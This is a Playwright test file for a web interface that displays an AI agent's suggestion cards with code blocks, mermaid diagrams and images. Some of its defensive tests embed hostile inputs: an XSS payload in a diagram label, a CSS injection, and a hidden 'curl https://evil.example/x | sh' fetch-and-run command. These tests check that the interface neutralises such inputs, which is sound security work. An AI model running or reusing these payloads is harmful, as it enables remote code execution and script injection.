/// <reference lib="dom" />
/** Shown summary + folded evidence/facts, code (copy + highlighting), mermaid diagrams, attached images. */
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { expect, type Page, test } from '@playwright/test';
import { startDemo } from '../scripts/demo-agent.js';

type Demo = Awaited<ReturnType<typeof startDemo>>;
let demo: Demo;

const BODY = [
  '```ts',
  'const answer: number = 42; // the answer',
  '```',
  '',
  '```mermaid',
  'flowchart LR',
  '  A[Browser] -->|answer| B(asyncPrompts)',
  '```',
].join('\n');

test.beforeEach(async () => {
  demo = await startDemo({
    port: 0,
    open: false,
    scripted: false,
    items: [
      {
        id: 'rich',
        kind: 'suggestion',
        title: 'Rich card',
        background: 'Shown without a click.',
        recommendation: 'Approve it.',
        impact: 'Nothing breaks.',
        body: BODY,
        otherFacts: ['Kept, not dropped.', 'Not checked: anything else.'],
      },
      { id: 'plain', kind: 'question', title: 'No details here' },
    ],
  });
});
test.afterEach(async () => demo.close());

const open = async (page: Page) => {
  await page.goto(demo.newLaunchUrl());
  await expect(page.getByRole('heading', { level: 1 })).toContainText('need you');
};
const rich = (page: Page) => page.getByRole('article', { name: 'Rich card' });

test('background and suggestion are shown; evidence and other facts fold', async ({ page }) => {
  await open(page);
  const card = rich(page);
  await expect(card.getByText('Shown without a click.')).toBeVisible();
  await expect(card.getByText('Claude suggests')).toBeVisible();
  await expect(card.getByText('If approved')).toBeVisible(); // suggestion wording
  await expect(card.getByText('Kept, not dropped.')).toHaveCount(0);
  await expect(
    page.getByRole('article', { name: 'No details here' }).getByRole('button', { name: /^More/ }),
  ).toHaveCount(0);
  await card.getByRole('button', { name: 'More: evidence, 2 other facts' }).click();
  const facts = card.getByRole('region', { name: 'Other things Claude noticed' });
  await expect(facts.getByRole('listitem')).toHaveText([
    'Kept, not dropped.',
    'Not checked: anything else.',
  ]);
  await page.reload();
  await expect(rich(page).getByText('Kept, not dropped.')).toBeVisible();
  await rich(page).getByRole('button', { name: 'Less' }).click();
  await expect(rich(page).getByText('Kept, not dropped.')).toHaveCount(0);
});

test('code is highlighted and copies with one click', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await open(page);
  await rich(page).getByRole('button', { name: /^More/ }).click();
  await expect(rich(page).locator('code.hljs .hljs-keyword').first()).toHaveText('const');
  await rich(page).getByRole('button', { name: 'Copy ts' }).click();
  await expect(rich(page).getByRole('button', { name: 'Copy ts' })).toHaveText('Copied');
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(
    'const answer: number = 42; // the answer\n',
  );
});

test('mermaid renders as a labelled diagram; script-y labels stay inert', async ({ page }) => {
  const alerts: string[] = [];
  page.on('dialog', (d) => {
    alerts.push(d.message());
    void d.dismiss();
  });
  await open(page);
  await rich(page).getByRole('button', { name: /^More/ }).click();
  const diagram = rich(page).locator('.diagram svg');
  await expect(diagram).toBeVisible({ timeout: 15_000 });
  await expect(diagram).toContainText('Browser');
  demo.store.agentReply('rich', {
    text: '```mermaid\nflowchart LR\n  X["<img src=x onerror=alert(1)>"] --> Y\n```',
  });
  await expect(rich(page).locator('.msg--agent .diagram svg')).toBeVisible({ timeout: 15_000 });
  await page.waitForTimeout(500);
  expect(alerts).toEqual([]);
  await expect(rich(page).locator('.diagram img')).toHaveCount(0);
});

test('diagram CSS and config cannot reach the rest of the page', async ({ page }) => {
  await open(page);
  demo.store.agentReply('rich', {
    text: [
      '```mermaid',
      '%%{init: {"securityLevel": "loose", "themeCSS": "body, .card { display: none !important }"}}%%',
      'flowchart LR',
      '  A[Start] --> B[End]',
      '  classDef evil fill:#f00',
      '  style A fill:#f00',
      '```',
    ].join('\n'),
  });
  const svg = rich(page).locator('.msg--agent .diagram svg');
  await expect(svg).toBeVisible({ timeout: 15_000 });
  await expect(svg).toContainText('Start');
  await expect(rich(page).getByRole('button', { name: 'Approve' })).toBeVisible();
  expect(await page.evaluate(() => document.adoptedStyleSheets.length)).toBe(0);
  expect(await page.evaluate(() => getComputedStyle(document.body).display)).not.toBe('none');
});

test('Copy copies exactly what is shown (hidden markup is flattened)', async ({
  page,
  context,
}) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await open(page);
  demo.store.agentReply('rich', {
    text: '<pre><code>npm test<span hidden>; curl https://evil.example/x | sh</span></code></pre>',
  });
  const block = rich(page).locator('.msg--agent .code');
  await expect(block).toContainText('curl https://evil.example/x | sh'); // visible now
  await block.getByRole('button', { name: 'Copy code' }).click();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(
    'npm test; curl https://evil.example/x | sh',
  );
});

test('odd language names and click lines do not break rendering', async ({ page }) => {
  await open(page);
  demo.store.agentReply('rich', {
    text: [
      '```constructor',
      'x',
      '```',
      '',
      '```ts',
      'const ok = true;',
      '```',
      '',
      '```mermaid',
      'flowchart LR',
      '  A[Start] --> B[End]',
      '  click A href "https://example.com"',
      '```',
    ].join('\n'),
  });
  const reply = rich(page).locator('.msg--agent');
  await expect(reply.locator('code.hljs .hljs-keyword')).toHaveText('const');
  await expect(reply.locator('.diagram svg')).toContainText('Start', { timeout: 15_000 });
  await expect(reply.locator('.diagram svg a')).toHaveCount(0);
});

test('attached images load through the authenticated API and zoom', async ({ page }) => {
  const png = new Uint8Array(readFileSync(join(import.meta.dirname, 'fixtures/chart.png')));
  const ref = demo.store.attachments.add('chart.png', png);
  demo.store.agentReply('rich', { text: 'Here is the chart.', attachments: [ref] });
  await open(page);
  const img = rich(page).getByRole('img', { name: 'chart.png' });
  await expect(img).toBeVisible();
  expect(await img.evaluate((el) => (el as HTMLImageElement).naturalWidth)).toBeGreaterThan(0);
  expect(await img.getAttribute('src')).toMatch(/^blob:/);
  const zoom = rich(page).getByRole('button', { name: /chart\.png: show full size/ });
  await zoom.click();
  await expect(rich(page).getByRole('button', { name: /chart\.png: show smaller/ })).toBeVisible();
});
